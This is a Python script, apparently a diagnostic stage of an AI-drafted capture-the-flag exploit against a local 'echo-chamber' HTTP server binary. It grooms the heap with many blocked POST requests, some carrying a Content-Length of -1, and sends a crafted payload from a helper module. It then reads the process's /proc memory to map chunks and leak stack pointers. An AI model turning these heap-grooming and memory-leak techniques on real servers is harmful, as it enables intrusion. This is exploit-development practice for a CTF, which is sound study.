#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")

N = 8
SRC_MARK = b"C52SRC!!"
TRIG_MARK = b"C52TRIGMARK"
VICTIM_LEN = 0x220
VICTIM_PRIME = 0x3F


def u64(buf: bytes) -> int:
    return struct.unpack("<Q", buf)[0]


def new_source(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"POST /R52S{i:02d} HTTP/1.1\r\nContent-Length: -1\r\n\r\n".encode() + SRC_MARK)
    return s


def new_victim(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"POST /R52V{i:02d} HTTP/1.1\r\nContent-Length: {VICTIM_LEN}\r\n\r\n".encode() + b"V" * VICTIM_PRIME)
    return s


def new_trigger(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"GET /R52T{i:02d} HTTP/1.1\r\nX: ".encode() + TRIG_MARK + f"{i:02d}".encode() + b"\r\n")
    return s


def main() -> int:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    hb = int(os.environ.get("ECHO_HEAP_BASE", "0x55555555a000"), 0)
    with tempfile.TemporaryDirectory(prefix="echo-p52roles-") as td:
        rd = Path(td)
        p9.write_copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p9.TUNABLES
        proc = subprocess.Popen(["./chal"], cwd=rd, env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, start_new_session=True)
        socks: list[socket.socket] = []
        try:
            p9.wait_server(proc)
            p9.prespawn()
            source_body = hb + 0x2740
            old_victim_body = source_body + p9.SOURCE_TO_VICTIM

            old_source = p9.blocked_post("/SRC23", -1, p9.SRC_MARKER)
            socks.append(old_source)
            time.sleep(0.03)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLA{i}", 0x400, b"A"))
                time.sleep(0.005)
            old_victim = p9.blocked_post("/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME)
            socks.append(old_victim)
            time.sleep(0.03)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLB{i}", 0x400, b"B"))
                time.sleep(0.005)
            old_trigger = p9.two_header_trigger()
            socks.append(old_trigger)
            time.sleep(0.05)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLC{i}", 0x400, b"C"))
                time.sleep(0.005)
            time.sleep(0.2)

            payload = p9.build_payload(source_body, old_victim_body)
            old_source.sendall(payload[len(p9.SRC_MARKER) :])
            time.sleep(0.05)
            old_trigger.sendall(b"\r\n")
            p9.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
            if proc.poll() is not None:
                raise RuntimeError(proc.stderr.read().decode(errors="replace"))

            for maker in (new_source, new_victim, new_trigger):
                for i in range(N):
                    s = maker(i)
                    socks.append(s)
                    time.sleep(0.025)
            time.sleep(0.5)

            maps = p5.parse_maps(proc.pid)
            chal_base = p5.base_for(maps, "/chal")
            frames = p5.readn_frames(proc.pid, chal_base)
            srcs = []
            victims = []
            for fr in frames:
                data = int(fr["data"])
                mp = p5.mapping_for(maps, data)
                row = {
                    "fd": int(fr["fd"]),
                    "len": int(fr["length"]),
                    "nread": int(fr["nread"]),
                    "data": data,
                    "rbp": int(fr["rbp"]),
                    "data_slot": int(fr["data_slot"]),
                    "map_start": mp.start if mp else 0,
                    "map_line": mp.line if mp else "?",
                }
                if row["len"] == 0xFFFFFFFF and row["nread"] == len(SRC_MARK):
                    srcs.append(row)
                if row["len"] == VICTIM_LEN and row["nread"] == VICTIM_PRIME:
                    victims.append(row)

            trig_hits = []
            for i in range(N):
                for h in p5.find_bytes(proc.pid, TRIG_MARK + f"{i:02d}".encode()):
                    trig_hits.append((i, h))

            print("sources:")
            for i, row in enumerate(sorted(srcs, key=lambda r: (r["map_start"], r["data"]))):
                print(f"  S? fd={row['fd']} data={row['data']:#x} map={row['map_start']:#x} data_slot={row['data_slot']:#x}")
            print("victims:")
            for i, row in enumerate(sorted(victims, key=lambda r: (r["map_start"], r["data"]))):
                print(f"  V? fd={row['fd']} data={row['data']:#x} map={row['map_start']:#x} data_slot={row['data_slot']:#x}")
            print("trigger markers:")
            for idx, hit in sorted(trig_hits, key=lambda x: x[1]):
                mp = p5.mapping_for(maps, hit)
                # marker is inside Header->key value; chunk is nearby and enough for relative diagnostics.
                print(f"  T{idx:02d} hit={hit:#x} approx_chunk={hit-0x22:#x} map={mp.start if mp else 0:#x}")
            print("same-arena chunk headers:")
            memfd = os.open(f"/proc/{proc.pid}/mem", os.O_RDONLY)
            try:
                for src in sorted(srcs, key=lambda r: (r["map_start"], r["data"])):
                    s = src["data"]
                    same_v = [v for v in victims if v["map_start"] == src["map_start"]]
                    same_t = [(idx, h - 0x22) for idx, h in trig_hits if (p5.mapping_for(maps, h) and p5.mapping_for(maps, h).start == src["map_start"])]
                    if not same_v or not same_t:
                        continue
                    p = min(same_v, key=lambda v: abs(v["data"] - s))["data"]
                    t_idx, t = min(same_t, key=lambda x: abs(x[1] - p))
                    def q(addr: int) -> tuple[int, int]:
                        b = os.pread(memfd, 0x10, addr)
                        return u64(b[:8]), u64(b[8:16])
                    print(
                        f"  map={src['map_start']:#x} S={s:#x} P={p:#x} T{t_idx:02d}={t:#x} "
                        f"P-S={p-s:#x} T-P={t-p:#x} "
                        f"S_hdr={q(s-0x10)} P_hdr={q(p-0x10)} T_hdr={q(t)} "
                        f"Tnext={q(t+0x30)} Tnext2={q(t+0x40)}"
                    )
            finally:
                os.close(memfd)

            old_victim.sendall(b"D" * (p9.VICTIM_LEN - p9.VICTIM_PRIME))
            body = p9.recv_response(old_victim, timeout=5).split(b"\r\n\r\n", 1)[1]
            print("leaked helper order:")
            for n, (off, val) in enumerate(p9.scan_stack_ptrs(body)):
                role = "S" if n < N else "V" if n < 2 * N else "T"
                idx = n if n < N else n - N if n < 2 * N else n - 2 * N
                print(f"  {n:02d} {role}{idx:02d} body+{off:#x} stack={val:#x} data_slot={val-0x28e0:#x}")
            return 0
        finally:
            for s in socks:
                try:
                    s.close()
                except OSError:
                    pass
            if proc.poll() is None:
                try:
                    os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError:
                    pass
                try:
                    proc.wait(timeout=1)
                except subprocess.TimeoutExpired:
                    pass


if __name__ == "__main__":
    raise SystemExit(main())
